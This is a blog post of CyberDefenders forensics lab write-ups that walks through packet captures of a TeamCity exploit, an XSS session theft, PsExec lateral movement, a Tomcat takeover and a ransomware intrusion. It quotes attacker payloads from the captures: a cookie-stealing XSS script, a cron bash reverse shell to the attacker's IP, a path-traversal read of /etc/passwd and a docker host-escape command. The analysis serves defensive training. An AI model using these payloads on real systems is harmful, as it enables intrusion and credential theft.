---
title: "CyberDefenders' Labs"
draft: false
date: 2026-10-30T03:16:38.930Z
tags:
  - Network Forensics
  - Threat Intel
categories:
  - Writeup
lastmod: 2026-12-15T14:38:01.176Z
description: Nothing is that serious, so please choose peace.
cover: https://i.pinimg.com/1200x/a3/8c/bd/a38cbd1d6d6a1c4519f204926e5eca9d.jpg
banner: https://i.pinimg.com/1200x/a3/8c/bd/a38cbd1d6d6a1c4519f204926e5eca9d.jpg
---

![sea cat](/images/posts/cyberdefenders-lab-2f7e08/sea-cat-1795011086043-53ac82.jpg)

```
-------------------------------------
------ CyberDefenders [25/84] -------
-------------------------------------
----- Network Forensics [13/16] -----
-------------------------------------
1.1. Jetbrains (solved)
1.2. RetailBreach (solved)
1.3. PsExec Hunt (solved)
1.4. Tomcat Takeover (solved)
1.5. Bluesky Ransomware (solved)
1.6. Web Investigation (solved)
1.7. Hawkeye (solved)
1.8. DanaBot (solved)
1.9. XLMRat (solved)
1.10. HoneyBOT (solved)
1.11. OpenWire (solved)
1.12. PacketMaze (solved)
1.13. Acoustic (solved)
1.14. EscapeRoom (in progress, 11/17)
1.15. WireDive
1.16. NukeTheBrowser
-------------------------------------
-------- Threat Intel [8/11] --------
-------------------------------------
2.1. GrabThePhisher (solved)
2.2. Yellow RAT (solved)
2.3. IcedID (solved)
2.4. Red Stealer (solved)
2.5. Oski (solved)
2.6. 3CX Supply Chain (solved)
2.7. Tusk Infostealer (solved)
2.8. Lespion (solved)
2.9. BRabbit
2.10. PhishStrike
2.11. Intel101
-------------------------------------
------- Disk Forensics [2/12] -------
-------------------------------------
3.1. Insider (solved)
3.2. SilentBreach (solved)
3.3. Sysinternals
3.4. MrGamer
3.5. Hacked
3.6. AfricanFalls
3.7. HireMe
3.8. Phishy
3.9. Spotlight
3.10. CorporateSecrets
3.11. Hunter
3.12. SpottedInTheWild
-------------------------------------
------ Memory Forensics [1/12] ------
-------------------------------------
4.1. Redline (solved)
4.2. Ramnit
4.3. Reveal
4.4 BlackEnergy
4.5. Seized
4.6. MrRobot
4.7. Brave
4.8. DumpMe
4.9. NintendoHunt
4.10. TeamSpy
4.11. DeepDive
4.12. BankingTroubles
-------------------------------------
-- Log and Browser Artifacts [1/3] --
-------------------------------------
5.1. Hammered (solved)
5.2. KrakenKeyLogger
5.3. Eli
-------------------------------------
--------- Miscellany [0/6] ----------
-------------------------------------
6.1. Lockdown
6.2. AzurePot
6.3. l337 S4uc3
6.4. Injector
6.5. Ulysses
6.6. Szechuan Sauce
-------------------------------------
------ Malware Analysis [0/20] ------
-------------------------------------
7.1. FakeGPT
7.2. XWorm
7.3. GetPDF
7.4. Obfuscated
7.5. Emprisa Maldoc
7.6. XLM Macros
7.7. MalDoc101
7.8. RE101
7.9. RotaJakiro
7.10. Ransomed
7.11. Phobos
7.12. UnPackMe
7.13. $tealer
7.14. Flareon 1
7.15. Flareon 2
7.16. Flareon 3
7.17. Flareon 4
7.18. Flareon 5
7.19. Flareon 6
7.20. Flareon 7
-------------------------------------
------ Mobile Forensics [0/4] -------
-------------------------------------
8.1. The Crime
8.2. LGDroid
8.3. Jailbroken
8.4. Patrick
-------------------------------------
---- i'm lazy, no more writeups -----
-------------------------------------
```

# 1.1. Jetbrains

- **Date**: Oct 22, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 1
- **Category**: Network Forensics

We are presented with a packet capture and nine questions pertaining to it.

**Q1: Identifying the attacker's IP address helps trace the source and stop further attacks. What is the attacker's IP address?**

At first glance, the packet is fraught with a multitude of suspicious HTTP requests. Indeed, the vulnerability lies in the web server.

![.](/images/posts/0064.png)

The conversations of those HTTP stream reveals that there is an influx of requests from the IP `23.158.56.196`

![.](/images/posts/0065.png)

Moreover, those requests come in all sizes and shapes.

![.](/images/posts/0066.png)

To list a few suspicious HTTP payload in the packet:
```
- `GET /authenticationTest.html?csrf HTTP/1.1`
- `POST /generateId.html HTTP/1.1\r\n (application/x-www-form-urlencoded)`
- `POST /ajax.html HTTP/1.1\r\n (application/x-www-form-urlencoded)`
- `HTTP/1.1 200 (text/plain)`
- `GET /app/oauth/space/connections/project/_Root?fullMatch=false&capability=CREATE_SUB_CONNECTION&capability=ISSUE_USER_TOKEN&unwantedCapability=IS_SUB_CONNECTION&queryUserTokens=true&queryPendingType=true HTTP/1.1\r\n`
- `GET /admin/createProject.html?init=1&parentId=_Root&embedded=true&cameFromUrl=%2Ffavorite%2Fprojects HTTP/1.1\r\n`
- `POST /hax?jsp=/app/rest/users/id:2/tokens/mD5r0yemB0;.jsp HTTP/1.1\r\n`
```
![.](/images/posts/0067.png)

These are evidence of CSRF, [the Cross-Site Request Forgery attack](https://portswigger.net/web-security/csrf).

And they all coming from the aforementioned IP address, further reinforcing that it is indeed the attacker's.

`Answer: 23.158.56.196`

**Q2: To identify potential vulnerability exploitation, what version of our web server service is running?**

We've already known that HTTP requests are suspicious, as well as the attacker's IP address. Therefore let's apply the filter for that with: 

`ip.src == 23.158.56.196 && http`

In the response body of the request 

`GET /hax?jsp=/app/rest/server;.jsp`, 

you will find a metadata field called `<server version>`.

A more efficient method can be filtering for keyword, in this case, `server`.

`Answer: 2023.11.3`

**Q3: After identifying the version of our web server service, what CVE number corresponds to the vulnerability the attacker exploited?**

Upon looking up the vulnerability for TeamCity with the aforementioned server version, we found two relevant articles from [Splunk](https://www.splunk.com/en_us/blog/security/security-insights-jetbrains-teamcity-cve-2024-27198-and-cve-2024-27199.html) and [Rapid7](https://www.rapid7.com/blog/post/ra-cve-2024-27198-analysis/).

`Answer: CVE-2024-27198`

**Q4: What credentials did the attacker successfully use for Basic Auth against the TeamCity server?**

In the same request as of Q3, we can see the metadata (credentials) right down below.

`Answer: c91oyemw:CL5vzdwLuK`

**Q5: The attacker uploaded a webshell to ensure his access to the system. What is the name of the file that the attacker uploaded?**

> A web shell is a malicious script or small program uploaded to a compromised web server that lets an attacker control the server remotely through a standard web browser (HTTP or HTTPS). First, attackers break into a website or application by exploiting vulnerabilities such as unpatched software, weak passwords, file upload flaws, SQL injections,... Then, they upload a script written in a server-side language - most commonly PHP, ASP/ASPX, JSP, or Python - disguised as a normal file or hidden inside existing code. Instead of logging in through standard terminal tools (like SSH), the attacker could navigate to the uploaded script via a web URL and runs system commands, manages files, or accesses databases directly through the browser. Attackers use web shells during the post-exploitation phase for persistence, data theft, pivoting, or spreading malware.

Upon inspecting `POST /admin/pluginUpload.html` in the same HTTP stream, we can see the file that the attacker upload:

`Content-Disposition: form-data; name="file:fileToUpload"; filename="NSt8bHTg.zip"` 

Interestingly, scattering throughout the packet, we can also see the request with the name `POST /plugins/NSt8bHTg.jsp HTTP/1.1 (application/x-www-form-urlencoded)`, which is also the name of the file mentioned.

> This is an indication of a vulnerability called [Zip Slip](https://darkt.medium.com/zip-slip-leading-to-remote-command-execution-in-java-application-fd3c41150b71), wherein a malicious `.zip` file can contain path traversal filenames. If the application extracts the archive without validating file paths, the attacker can write a backdoor `.jsp` file directly into the server's web root, leading to Remote Code Execution (RCE).

`Answer: NSt8bHTg.zip`

**Q6: When did the attacker execute their first command via the web shell?**

Apply the filter for the attacker's IP address and the keyword "cmd":

`ip.addr == 23.158.56.196 && frame contains "cmd"`

Look for the first one (which is `cmd=ls`, executed via the `.jsp` web shell), and view the UTC Arrival Time.

`Answer: 2024-06-30 08:03`

**Q7: The attacker tampered with a text file that contained the credentials of the admin user of the webserver. What new username and password did the attacker write in the file?**

We keep searching along the lines of `cmd` (since the question tell us that the attacker **wrote** something). Indeed, we encounter a request that contains that mentioned command:

`cmd=bash -c echo "username:a1l4m,password:youarecompromised" > /tmp/Creds.txt`

`Answer: a1l4m:youarecompromised`

**Q8: Q7 showed the attacker writing false credentials into Creds.txt. Which MITRE ATT&CK sub-technique (Data Manipulation family) describes that specific file-write action?**

![image](/images/posts/dreamhack-933703/image-1792857821949-684f88.png)

Well, there is only three sub-techniques. Initially, I'm torn between Stored Data Manipulation (T1565.001) and Transmitted Data Manipulation (T1565.002)

> **Stored Data Manipulation (T1565.001)**: *"Adversaries may insert, delete, or manipulate data at rest in order to influence external outcomes or hide activity, thus threatening the integrity of the data. By manipulating stored data, adversaries may attempt to affect a business process, organizational understanding, and decision making."*
> 
> **Transmitted Data Manipulation (T1565.002)**: *"Adversaries may alter data en route to storage or other systems in order to manipulate external outcomes or hide activity, thus threatening the integrity of the data. By manipulating transmitted data, adversaries may attempt to affect a business process, organizational understanding, and decision making."*

After some pondering, well, we can come to a plausible conclusion that: the attacker used a web shell to run some commands to change data stored on the server, like, the `Creds.txt` is pretty much static. And there is no sign of altering any data en route to the server or modifying system processes that I know of.

`Answer: T1565.001`

**Q9: Immediately after gaining a shell, the attacker executed a docker command that mounted the host filesystem and chrooted into it - providing full host access. What was that exact command?**

The keyword this time to filter should be `docker` and `chroot`.

![image](/images/posts/dreamhack-933703/image-1792899790542-0fe7b0.png)


`Answer: docker run --rm -it -v /:/host ubuntu chroot /host`


# 1.2. RetailBreach

- **Date**: Oct 24, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 1
- **Category**: Network Forensics

**Q1: Identifying an attacker's IP address is crucial for mapping the attack's extent and planning an effective response. What is the attacker's IP address?**

We can see that there are two different IP addresses in the HTTP session. The first client IP (135.143.142.5) logged in normally, while the second IP (111.224.180.128) failed initial login attempts, before hijacking the active session token.

`Answer: 111.224.180.128`

**Q2: The attacker used a directory brute-forcing tool to discover hidden paths. Which tool did the attacker use to perform the brute-forcing?**

We can see an influx of HTTP GET requests from the attacker, with the form of `./passwd`, `./htpasswd`, `/chpasswd`,... Upon clicking on these requests, we can see this directory brute-forcing use `gobuster`.

`Answer: gobuster`

**Q3: Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by users. Can you specify the XSS payload that the attacker used to compromise the integrity of the web application?**

Applying the filter for the IP address of the attacker, as well as the the keyword `script`, we can find out the XSS payload.

![image](/images/posts/dreamhack-933703/image-1792899900701-b0b553.png)

`Answer: <script>fetch('http://111.224.180.128/' + document.cookie);</script>`

**Q4: Pinpointing the exact moment an admin user encounters the injected malicious script is crucial for understanding the timeline of a security breach. Can you provide the UTC timestamp when the admin user first visited the page containing the injected malicious script?**

From the previous question, we can see that the attacker execute the XSS in `/reviews.php`. And we have also inferred that `135.143.142.5` is IP address of the admin. Therefore, we just need to locate the first time the admin access that page.

`Answer: 2024–03–29 12:09`

**Q5: The theft of a session token through XSS is a serious security breach that allows unauthorized access. Can you provide the session token that the attacker acquired and used for this unauthorized access?**

The admin encountered the malicious script in the previous question, and right after the attacker has successfully access the privilege unauthorizedly, from which you can see the session token.

`Answer: lqkctf24s9h9lg67teu8uevn3q`

**Q6: Identifying which scripts have been exploited is crucial for mitigating vulnerabilities in a web application. What is the name of the script that was exploited by the attacker?**

Let's utilize the newfounded session token. Filtering for the "session token" and the "attacker's IP address":

`ip.addr == 111.224.180.128 && frame contains "lqkctf24s9h9lg67teu8uevn3q"`

Among the request, there is this suspicious one:

`GET /admin/log_viewer.php?file=../../../../../etc/passwd`

This suggests the attacker was attempting to access sensitive system files via `?file=` parameter.

> `log_viewer.php` is a PHP script. It is commonly used as a web-based utility to read, format, and display server or application log files (such as Apache, Nginx, Dolibarr, or custom framework logs) directly inside a browser. In some web applications or plugins, `log_viewer.php` or similar log-viewing endpoints can also be targets for security vulnerabilities or exploitation if they lack proper authentication or input validation (such as path traversal or cross-site scripting).

`Answer: log_viewer.php`

**Q7: Exploiting vulnerabilities to access sensitive system files is a common tactic used by attackers. Can you identify the specific payload the attacker used to access a sensitive system file?**

The answer lies in the payload of the previous question. The script `log_viewer.php` is indeed accessed and exploited via path traversal.

`Answer: ../../../../../etc/passwd`

# 1.3. PsExec Hunt

- **Date**: Oct 24, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 2
- **Category**: Network Forensics

**Q1. To effectively trace the attacker's activities within our network, can you identify the IP address of the machine from which the attacker initially gained access?**

At first glance, there is a large amount of traffic of SMB2 under NetBIOS.

![image](/images/posts/rstcon-ctf-2026-f495bb/image-1793246130295-3fbd9a.png)

> A large amount of SMB (Server Message Block) traffic running under NetBIOS usually indicates legacy Windows networking activity, active file/printer sharing, or a potential network scanning/malware spreading event.
> 
> In modern networks, SMB typically runs directly over TCP port 445 (Active Directory / Direct Host). When you see it heavily wrapped in NetBIOS (ports 137, 138, and 139), it points to specific architectural behaviors or anomalies.

There is also an influx of traffic from the IP address `10.0.0.130`.

![image](/images/posts/rstcon-ctf-2026-f495bb/image-1793245575147-b7164d.png)

And we can see that, across the SMB2 traffic, there is `10.0.0.131`, who is responsible for all the response. And there is `10.0.0.130`, the address behind all those requests. They share thousands of packet with each other.

![image](/images/posts/rstcon-ctf-2026-f495bb/image-1793246593913-250dae.png)

Moreover, the requests from `10.0.0.130` are particularly suspicious. There is one requesting admin, and there is one creating `PSEXESVC.exe`

![image](/images/posts/rstcon-ctf-2026-f495bb/image-1793284642779-1ac8f7.png)

From these information, I suppose we can conclude that `10.0.0.130` is our attacker's IP address.

`Answer: 10.0.0.130`

**Q2. To fully understand the extent of the breach, can you determine the machine's hostname to which the attacker first pivoted?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793351530886-04d018.png)

At first, I thought it was `Marketing-PC`, since there are early signs of enumeration targeting that host. However, there is something deeper than that.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793350737246-61fb99.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793351925671-4e8a53.png)

There are clusters of SMB2 traffic, which are attempting to:

**- Q3: NTLMSSP_AUTH, User: \ssales**

**- Q4: Write psexesvc.exe**

I suppose, these are signs of the attacker has successfully gained access of the workstation.

Upon follow those streams, (be it TCP or SMB2), we can see fragments of the workstation "SALES-PC" throughout the NTLMSSP payload. 

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793350902549-b83971.png)

This confirmed SALES-PC as the first machine the attacker compromised after gaining access.

`Answer: Sales-PC`

**Q3. Knowing the username of the account the attacker used for authentication will give us insights into the extent of the breach. What is the username utilized by the attacker for authentication?**

`Answer: ssales`

**Q4. After figuring out how the attacker moved within our network, we need to know what they did on the target machine. What's the name of the service executable the attacker set up on the target?**

`Answer: psexesvc.exe`

**Q5. We need to know how the attacker installed the service on the compromised machine to understand the attacker's lateral movement tactics. This can help identify other affected systems. Which network share was used by PsExec to install the service on the target machine?**

First things first, what is even network share?

> - *A network share is a resource on one computer that other computers can access over a network. It is usually a folder, but it can also be a printer or a service. Network Sharing Protocols include SMB, NFS, AFP.*
>
> - A network share is normally identified by the path `\\ComputerName\ShareName`. The `$` at the end of some Windows share names means the share is hidden from normal browsing. For example:
>   -  `\\PC\Documents` indicates a regular share
>   - `\\PC\C$` indicates a hidden administrative share

Across the packet, we can only see two network share (Tree Connect requests) `ADMIN$` and `IPC$`. They are built-in hidden administrative shares created automatically by Windows operating systems

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793627699063-952b11.png)

Let's delve into the function of both of the network shares.
- `ADMIN$ (Administration Share)` allows remote administrators with proper credentials to manage system files, deploy updates, or inspect configuration settings across the network without needing physical access to the machine.
- `IPC$ (Inter-Process Communication Share)` facilitates inter-process communication, named pipe connections, remote procedure calls (RPC), and authentication/permission checks between networked computers before other standard shares can be accessed.

That said, we now have the answer to Q5 and Q6.

`Answer: ADMIN$`

**Q6. We must identify the network share used to communicate between the two machines. Which network share did PsExec use for communication?**

`Answer: IPC$`


**Q7. Now that we have a clearer picture of the attacker's activities on the compromised machine, it's important to identify any further lateral movement. What is the hostname of the second machine the attacker targeted to pivot within our network?**

If you follow the stream chronologically, you can see that down the end of the packet, the target became `Marketing-PC` rather than the `Sales-PC` at the outset.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793629966303-95d101.png)

`Answer: Marketing-PC`

# 1.4. Tomcat Takeover
- **Date**: Oct 30, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 2
- **Category**: Network Forensics

> *"Apache Tomcat is a free and open-source implementation of the Jakarta EE Servlet, Pages, Expression Language, WebSocket, Annotations and Authentication technologies. It provides a "pure Java" HTTP web server environment in which Java code can also run."*

**Q1. Given the suspicious activity detected on the web server, the PCAP file reveals a series of requests across various ports, indicating potential scanning behavior. Can you identify the source IP address responsible for initiating these requests on our server?**

The `Dst. Port` of requests from the IP address `14.0.0.120` varies. 

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793631477202-e9b04a.png)
![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793631516127-8f7edd.png)
![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793631528974-5e3324.png)

Moreover, there is a suspiciously high volume of `TCP SYN` (initiate a connection) and `TCP RST/ACK` (acknowledge the request but reset/reject the connection) traffic in from the source to the destination, in a very short span.

That pattern strongly suggests an automated SYN port scan: one host is checking which ports respond. A large number of SYN packets aimed at one port could instead suggest a SYN flood. Traffic volume alone cannot prove intent; but if you know, you know.

`Answer: 14.0.0.120`

**Q2. Based on the identified IP address associated with the attacker, can you identify the country from which the attacker's activities originated?**

At first, I suppose we need to scavenger hunt this information in the packet capture, like other queries. However, it turns out that the intended approach is to perform an [IP lookup](https://www.ip2location.com/14.0.0.120). This effectively reveals the geological data of the IP address, which in fact originating in Guangzhou, China.

`Answer: China`

**Q3. From the PCAP file, multiple open ports were detected as a result of the attacker's active scan. Which of these ports provides access to the web server admin panel?**

After the incessant port scanning, `Dst. Port: 8080` finally provides a breakthrough, allowing the attacker to successfully call a `GET` request to the web server, and subsequently, access the admin panel.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793633418373-780172.png)

`Answer: 8080`

**Q4. Following the discovery of open ports on our server, it appears that the attacker attempted to enumerate and uncover directories and files on our web server. Which tools can you identify from the analysis that assisted the attacker in this enumeration process?**

This is common knowledge, but to confirm the methodology, we have:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793634198166-e20ff4.png)

`Answer: gobuster`

**Q5. After enumerating directories on our web server, the attacker made numerous requests to identify administrative interfaces. Which directory related to the admin panel did the attacker uncover? (Provide the path including the leading slash, e.g. /path)**

I attempted to inspect `GET /admin`, with a view to discover more about the admin panel.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793635031299-91f5b3.png)

Noticeably, in the same stream, there is also a host of requests to the `/manager` directory. 

We can therefore infer that, the `/manager` directory (which has been discovered by the port scanner) seems to associated with the admin panel, in the Apache Tomcat web server.

`Answer: /manager`

**Q6. After accessing the admin panel, the attacker brute-forced the login. What credentials did the attacker successfully use? (Provide them in username:password format)**

Initially, I tried to filter for `username`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793635670695-c0c7e2.png)

However, this is not the correct credential. To be fair, these TCP traffic do not reveal much, so let's try again with `manager` and `http`.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793638606343-008f19.png)

This give us a much better view of what really happened. We can see that there is some trial and error at play, with multiple `401 Unauthorized`, suggesting that the attacker tried to login and failed multipled times.

The credential of their failed attempts is `dG9tY2F0OnMzY3IzdA==`, which is... `tomcat:s3cr3t`, similar to the one we have discovered above.

But in the end, the attacker has successfully accessed the admin panel via `/manager`, and call some suspicious actions such as

- `GET /manager/images/tomcat.gif HTTP/1.1`
- `GET /JXQOZY/ HTTP/1.1`

We can trace back to the successful authorization from those behaviors, which is the last `GET /manager/html` we can see in the image above. In fact, it used a rather different credential: `YWRtaW46dG9tY2F0==`, which is `admin:tomcat` - the correct answer to this question.

`Answer: admin:tomcat`

**Q7. Once inside the admin panel, the attacker attempted to upload a file with the intent of establishing a reverse shell. Can you identify the name of this malicious file from the captured data?**

Following the suspicious `GET /JXQOZY/ HTTP/1.1`, we can see that the attacker actually try to deploy the file `JXQOZY.war`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793677380023-ee2454.png)

> A `.war` (Web Application Archive) file is a standard package format used to deploy Java-based web applications on web servers/servlet containers (Apache Tomcat, JBoss, WildFly). By itself, a `.war` file is just a ZIP archive containing Java classes, JSPs, HTML files, and configuration data.
>
> That said, `.war` (or `.jar` in general) is benign intrinsically. They only become malicious when an attacker embeds unauthorized code (web shell, backdoor, or RCE payload) inside the archive and deploys or uploads it to a vulnerable server.

Moreover, the file was in fact successfully uploaded and accessed by the attacker afterwards, resulting in the `HTTP/1.1 200 OK` response from the server.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793679283691-136ae2.png)

`Answer: JXQOZY.war`

**Q8. After the attacker established a reverse shell on our server, the payload connects back to the attacker's machine. From the analysis, what is the callback destination in IP:port format?**

Having established the shell, the attacker performed a host of commands afterwards, such as `whoami`, `cd /tmp`, `pwd`. These are simple, but there is a more noteworthy command:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793682176146-c509d8.png)

`echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'" > cron`

> `cron` is a time-based job scheduler in Unix-like operating systems, which can run scripts, commands, or software routines at specified times or regular intervals. A scheduled job is known as a `cron job`.

The command overwrites `cron`, rendering it to spawn the malicious reverse shell payload every minutes. Specificially, it redirects `stdin` and `stdout` to the open TCP connection at the IP address `14.0.0.120` on port `443`. This is typical of a persistent RCE.

`Answer: 14.0.0.120:443`

# 1.5. BlueSky Ransomware
- **Date**: Nov 11, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 2 - Level 4
- **Category**: Network Forensics

**Q1. Knowing the source IP of the attack allows security teams to respond to potential threats quickly. Can you identify the source IP responsible for potential port scanning activity?**

Throughout the packet, there is only an influx of `TCP [SYN]` traffic from `87.96.21.84` to `87.96.21.81`. And the ports of the packets change every single time. The `87.96.21.81` also replied `87.96.21.84` with a lot of `TCP [RST, ACK]`.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794363358915-b453ae.png)

`Answer: 87.96.21.84`

**Q2. During the investigation, it's essential to determine the account targeted by the attacker. Can you identify the targeted account username?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794363765856-bf135d.png)

Immediately after the time the port scanning has finished, there is a host of [TDS](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-tds/893fcc7e-8a39-4b3c-815a-773b7b982c50) traffic, with a range of message:
- TDS7 pre-login message
- Response
- Client Hello
- Server Hello, Certificate, Server Key Exchange, Server Hello Done
- Client Key Exchange, Change Cipher Spec, Encrypted Handshake Message
- Change Cipher Spec, Encrypted Handshake Message
- Application Data

We have a better view of the TDS traffic upon filtering for it:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794364296456-d2f07a.png)

- The red part (that happened right after the port scanning) is the initial connection requests & responses of the TDS protocol.
- The yellow part is the successful authentication request & response of the TDS protocol
- The orange part is the client requests & server responses of the TDS protocol.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794365816101-c60370.png)

The pre-login message merely contains basic information:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794365093210-6b568b.png)

However, the successful `TDS7 login` reveals the sensitive correct credentials (including the targeted username and password).

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794365268920-6ffee7.png)

> Interestingly, the `sa` (System Administrator) username is the default built-in administrator account in Microsoft SQL Server that possesses full `sysadmin` server-level privileges.
>
> Moreover, this influx of Tabular Data Stream (TDS) traffic targeting Microsoft SQL Server (typically on TCP Port 1433) is a serious scenario that usually indicates one of three things:
> - An Active Brute-Force or Credential Stuffing Attack: Automated scanners and botnets frequently target internet-exposed SQL Servers to guess password credentials (especially for the default `sa` account).
> - Reconnaissance & Fingerprinting: Attackers send massive waves of unauthenticated PRELOGIN TDS packets to enumerate database versions, configurations, and patch levels without triggering login-failure alerts.
> - A Network Denial of Service (DoS/DDoS): Flood traffic attempting to exhaust the server’s available TCP connections, ephemeral ports, or processing queues.
>
> In our lab, it probably alludes at the first or the second case.

`Answer: sa`

**Q3. We need to determine if the attacker succeeded in gaining access. Can you provide the correct password discovered by the attacker?**

`Answer: cyb3rd3f3nd3r$`

**Q4. Attackers often change some settings to facilitate lateral movement within a network. What setting did the attacker enable to control the target host further and execute further commands?**

> Lateral movement (classified as [MITRE ATT&CK Tactic TA0008](https://attack.mitre.org/tactics/TA0008/)) refers to the techniques that cyber attackers use after gaining an initial foothold in a network to navigate sideways, escalate privileges, and reach high-value targets such as domain controllers or sensitive databases.

Follow the TCP stream of the SQL batch after the successful login:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794368792546-0850e6.png)

We can see that the attacker has configured the setting option `xp_cmdshell`, switching from `0` to `1` to be specific.

> SQL queries normally work with database data. [xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql?view=sql-server-ver17) is an extended stored procedure that crosses into the operating system: it asks the SQL Server machine to run a Windows command and returns the command’s text output to the SQL caller. For example, EXEC [xp_cmdshell](https://youtu.be/0upe1aZPg8M) 'whoami'; reports the Windows account used to run the command. It runs synchronously, so the SQL call waits for the command to finish.
>
> The Windows permissions matter. For a highly privileged SQL Server caller, the command runs with the SQL Server service account’s permissions. A permitted caller outside the sysadmin role uses a separately configured proxy account. Because this feature can turn database access into operating system command execution, it is disabled by default on new [SQL Server installations](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option).

`Answer: xp_cmdshell`

**Q5. Process injection is often used by attackers to escalate privileges within a system. What process did the attacker inject the C2 into to gain administrative privileges?**

After having configured the `xp_cmdshell`, the SQL Batchs that follow reveals that the attacker used it to upload a executable reverse shell into `tmp`, probaly for gaining initial access.

This is seemingly corresponding to the events happened in the log. Following the task in `MSSQLSERVER`, we can see there are activities in `PowerShell`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794369189801-b4807d.png)

And we can see the attacker used `MSFConsole`, an interactive control center platform, to inject [winlogon.exe](https://quantrimang.com/cong-nghe/windows-logon-application-la-gi-va-tai-sao-no-lai-chay-tren-he-thong-149728) as the host application.

> More reference of `winlogon.exe`
> - [What is winlogon.exe?](https://youtu.be/_i_F0UJVg_0)
> - [How Windows Logon works?](https://youtu.be/42I317fvaGo)

`Answer: winlogon.exe`

**Q6. Following privilege escalation, the attacker attempted to download a file. Can you identify the URL of this file downloaded?**

After the TDS traffic, we then see an large amount of TCP & SSLv2, a bit of DNS and ICMP, and then HTTP. The first HTTP request we encounter is `GET /checking.ps1` from the attacker host. Seem like the attacker is downloading/deploying this PS1 file.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794371339917-14c72e.png)

> A `.ps1` file is a plain text file containing a sequence of commands written for Windows PowerShell, Microsoft's automation and task-management framework.

`Answer: http://87.96.21.84/checking.ps1`

**Q7. Understanding which group Security Identifier (SID) the malicious script checks to verify the current user's privileges can provide insights into the attacker's intentions. Can you provide the specific Group SID that is being checked?**

The `checking.ps1` is the malicious script in question.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794371371108-2de1c5.png)

Microsoft has detailed documentation about [Group SIDs](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers) here, including their definition, how they works, and its architecture:

> The components of a `SID` are easier to visualize when SIDs are converted from a binary to a string format by using standard notation: `S-R-X-Y1-Y2-Yn-1-Yn`, in that:


| Component | Description |
| --------- | ----------- |
| S | Indicates that the string is a SID |
| R	| Indicates the revision level |
| X	| Indicates the identifier authority value |
| Y	| Represents a series of subauthority values, where n is the number of values |

In the above image, at the very first line of `checking.ps1`

> The capture contains script or command evidence from the infection. The raw excerpt has been omitted.

This line of code check for the SID `S-1-5-32-544`

`Answer: S-1-5-32-544`

**Q8. Windows Defender plays a critical role in defending against cyber threats. If an attacker disables it, the system becomes more vulnerable to further attacks. What are the registry keys used by the attacker to disable Windows Defender functionalities? Provide them in the same order found.**

Inspecting the `checking.ps1` deeper, we can see that the script is using the following `defenderRegistryKeys` to disable the functionalities of Windows Defender.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794372794633-828214.png)

> According to [Microsoft Documentation](https://learn.microsoft.com/vi-vn/defender-endpoint/troubleshoot-service-startup-problems), **Windows Defender Event ID 5007** indicates that the configuration settings for Microsoft Defender Antivirus have changed.
>
> The registry path `HKLM:\SOFTWARE\Microsoft\Windows Defender` contains the configuration of Microsoft Defender Antivirus. It is the core local registry key used by Windows to store operational settings, service states, paths, and platform diagnostic information for Microsoft Defender Antivirus.

`Answer: DisableAntiSpyware, DisableRoutinelyTakingAction, DisableRealtimeMonitoring, SubmitSamplesConsent, SpynetReporting`

**Q9. Can you determine the URL of the second file downloaded by the attacker?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794381368178-98daf7.png)

`checking.ps1` then is called to download `del.ps1` first, and then `ichigo-lite.ps1`. Filtering for `http` for a better view in the chronological order.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794381008104-69755d.png)

`Answer: http://87.96.21.84/del.ps1`

**Q10. Identifying malicious tasks and understanding how they were used for persistence helps in fortifying defenses against future attacks. What's the full name of the task created by the attacker to maintain persistence?**

In `checking.ps1` at the payload that download the next two files `del.ps1` and `ichigo-lite.ps1`

> The capture contains script or command evidence from the infection. The raw excerpt has been omitted.

Notably, there is `schtasks.exe` - a command that creates a Windows Scheduled Task, which is commonplace in [MITRE ATT&CK Technique T1053.005](https://attack.mitre.org/techniques/T1053/005/). Moreover, it is designed to running a script automatically at every 4 hours `/sc HOURLY /mo 4` with the highest possible system privileges `/ru SYSTEM`, pointing at the persistence tactic.

`/tr` stands for task run, specifying the command or script to execute when the task triggers. In this case, it launches `Command Prompt (cmd.exe)` to run a PowerShell script `C:\ProgramData\del.ps1` with execution policies bypassed [raw excerpt omitted].

`/tn` stands for task name, which is `"\Microsoft\Windows\MUI\LPupdate"` - the answer for the question.

